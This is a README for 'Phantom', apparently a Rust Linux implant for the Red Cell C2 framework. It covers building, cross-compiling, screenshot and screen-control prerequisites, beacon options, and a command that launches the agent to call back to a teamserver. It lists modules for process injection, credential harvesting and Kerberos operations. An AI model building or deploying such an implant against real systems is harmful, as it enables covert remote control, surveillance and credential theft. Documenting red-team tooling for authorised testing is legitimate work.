# Phantom — Linux Rust Agent

Phantom is a Linux implant for Red Cell C2. It implements the Havoc Demon binary protocol
over HTTP, allowing it to check in to a running Red Cell teamserver and receive tasks.

## Protocol compatibility

Phantom uses the same Demon wire framing as the original Havoc agent:

- `0xDEADBEEF` magic value in every packet header
- AES-256-CTR encryption with per-agent session keys
- `DEMON_INIT` (command ID 99) registration handshake
- `COMMAND_GET_JOB` (1) polling loop
- `COMMAND_CHECKIN` (100) metadata report
- Monotonic CTR mode — the counter advances across packets rather than resetting

## Build

### Prerequisites

```bash
rustup target add x86_64-unknown-linux-gnu
sudo apt-get install pkg-config libx11-dev libxext-dev
```

`libx11-dev` / `libxext-dev` 是截图与屏幕控制功能需要的 X11 头文件；
运行期仍由 `x11-dl` 通过 `dlopen` 打开 `libX11.so.6` / `libXtst.so.6`。

### Release build (dynamically linked against glibc, x86_64 Linux)

```bash
cargo build --release -p phantom --target x86_64-unknown-linux-gnu -j 8
```

产物路径：

```
target/x86_64-unknown-linux-gnu/release/phantom
```

### 为什么用 glibc 动态链接，而不是 musl 静态链接

早期版本用 `x86_64-unknown-linux-musl` 产出静态 ELF，好处是"一台机器编译、
到处运行"，目标机不需要任何运行库。**但这个方案对 Phantom 是错的**：

- Phantom 的截图（`x11-dl`）和屏幕控制（XTest）都在运行期用 `dlopen`
  打开 `libX11.so.6` / `libXtst.so.6`；
- musl 静态链接的可执行文件没有动态加载器（`ld-linux`），`dlopen` 必然失败；
- 实测现象：日志里反复出现
  `WARN screenshot capture failed error=no screenshot tool available
  (tried native X11, scrot, import, grim, gnome-screenshot)`，
  屏幕控制则完全静默无效。

改成 `x86_64-unknown-linux-gnu` 动态链接后，产物自带 `PT_INTERP`
（`/lib64/ld-linux-x86-64.so.2`），`dlopen` 正常工作，截图与屏幕控制都恢复。

代价是要求目标机 glibc 版本足够新。为兼容老系统，交叉编译时用 zig 把
glibc 下限压到 2.17（CentOS 7 / Debian 8 及以上均可运行）。

### 非 Linux 主机：用 zig 交叉编译（不需要 Linux 机器）

Phantom 依赖 Linux 专有内核接口，而且这些依赖全部出现在**编译期**，
不能用运行时分支绕开。直接在本机 `cargo build` 必然失败：

- `libc::dlopen` / `libc::RTLD_LAZY` / `libc::dlsym` —— `command/inject/dlopen.rs`
- `/proc/sys/kernel/yama/ptrace_scope` —— `command/inject/ptrace.rs`
- `x11_dl::xlib::XOpenDisplay` —— `command/screenshot.rs`
- `libc::fork()` —— `sleep_obfuscate.rs`
- `/proc` 采集 —— `command/harvest.rs`、`kerberos/ops.rs`

在 Windows 本机实测报 `error[E0425]: cannot find function 'dlopen' in crate 'libc'`。

但这并不意味着必须有 Linux 机器。只要把 `--target` 指到 Linux，
`cfg(target_os = "linux")` 分支就会正常参与编译；缺的只是一个能产出
Linux ELF 的链接器。zig 自带的 `zig cc` 可以直接充当这个链接器：

```powershell
# 一次性准备
rustup target add x86_64-unknown-linux-gnu
pip install ziglang                      # 或从 ziglang.org 解压，把 zig 加入 PATH
setx ZIG "C:\Program Files\Python315\Lib\site-packages\ziglang\zig.exe"

# 每次构建
cargo zigbuild --release -p phantom --target x86_64-unknown-linux-gnu.2.17 -j 8
```

产物路径（注意 cargo-zigbuild 的 `.2.17` 后缀只作用于链接参数，
产物目录不带后缀）：

```
target/x86_64-unknown-linux-gnu/release/phantom
```

实测（2026-11-20，Windows 11 + rustc 1.99.1 + zig 0.17.1）：44 秒完成，
产物 4,542,888 字节，`ELF64 x86-64`，`PT_INTERP` 存在（动态链接），
最高只依赖 `GLIBC_2.17`，`dlopen` 可用，截图与屏幕控制正常。

`ZIG` 环境变量或 PATH 中的 zig 会被 SmartLink 的载荷生成器自动识别：
命中时界面里的 Phantom 构建会走 `cargo zigbuild` + glibc 2.17 目标，
不再提示"只能由 Linux teamserver 构建"。

注意 workspace `Cargo.toml` 的 `default-members` 故意排除 phantom，
所以要用 `-p phantom`，不能用 `--workspace`。

### Build notes

- 首次全量构建约 5 分钟（8 核并行，400+ 依赖从零编译）。
- 用 zig 交叉编译时，日志里的 `libc::time_t` deprecation warning 来自目标
  glibc 头文件，不影响功能。
- crates.io 索引在国内网络下极慢时，换清华 sparse 镜像：
  `registry = "sparse+https://mirrors.tuna.tsinghua.edu.cn/crates.io-index/"`

### 截图与屏幕控制的运行前提

两个功能都依赖 X11（`libX11.so.6` / `libXtst.so.6`，运行期 `dlopen`），并且都作用在
`DISPLAY` 指向的那个会话上：

- 目标机必须有 X 服务器：真实桌面，或 Xvfb 这类虚拟屏。纯 Wayland 原生窗口收不到
  XTest 注入（跑在 XWayland 里的应用仍然可用）。
- **至少要有一个常驻 X 客户端**。Xvfb 上既没有窗口也没有客户端连接时，注入后的指针
  会被 X 服务器的 reset 语义拉回屏幕中心，看起来像「屏幕控制没生效」；真实桌面天然满足
  这一点，靶场里可以给 Xvfb 加 `-noreset`，或保留一个建过窗口的客户端。
- 归一化坐标是按满量程映射到 `宽-1` / `高-1` 的，反算回像素会差 ±1 px，属设计内。

实测（2026-11-20，10.10.10.61 / Debian 13 / Xvfb `:99` 1024x768）：截图返回合法 PNG
（3919 B，loot `kind=screenshot`）；`command 2600` 的 `move_abs`、鼠标按下抬起、键盘、
文本、滚轮全部被靶机侧窗口收到。

## Usage

```
phantom [OPTIONS]

Options:
  --server   <URL>        Teamserver callback URL  [env: PHANTOM_SERVER]
  --sleep    <ms>         Callback interval in milliseconds  [env: PHANTOM_SLEEP, default: 5000]
  --jitter   <pct>        Sleep jitter percentage 0-100  [env: PHANTOM_JITTER, default: 0]
  --kill-date <timestamp> Unix timestamp after which the agent exits  [env: PHANTOM_KILL_DATE]
  --cert-pin <PEM>        PEM-encoded server certificate for TLS pinning  [env: PHANTOM_CERT_PIN]
  -h, --help              Print this help message
```

Environment variables take precedence over defaults; CLI flags take precedence over
environment variables.

### Minimal example

```bash
./phantom --server http://192.168.1.10:40056/havoc
```

The agent registers once (`DEMON_INIT`), then polls for jobs at the configured interval.
On first checkin the agent will appear in the Red Cell client agent list.

## Architecture

```
main.rs           entry point — logging init, config load, run loop
config.rs         PhantomConfig — CLI + env var resolution
agent.rs          PhantomAgent — registration → poll → dispatch loop
protocol.rs       Demon packet builders and response parsers
transport.rs      HTTP transport backed by reqwest (rustls, optional cert pinning)
command.rs        task dispatch handlers (exec, exit, fs, process, network, …)
parser.rs         little-endian task payload parser helpers
error.rs          PhantomError type
```

## Tests

```bash
# unit and integration tests (no network required)
cargo test -p phantom

# end-to-end tests against a live teamserver (requires --features integration)
cargo test -p phantom --features integration
```
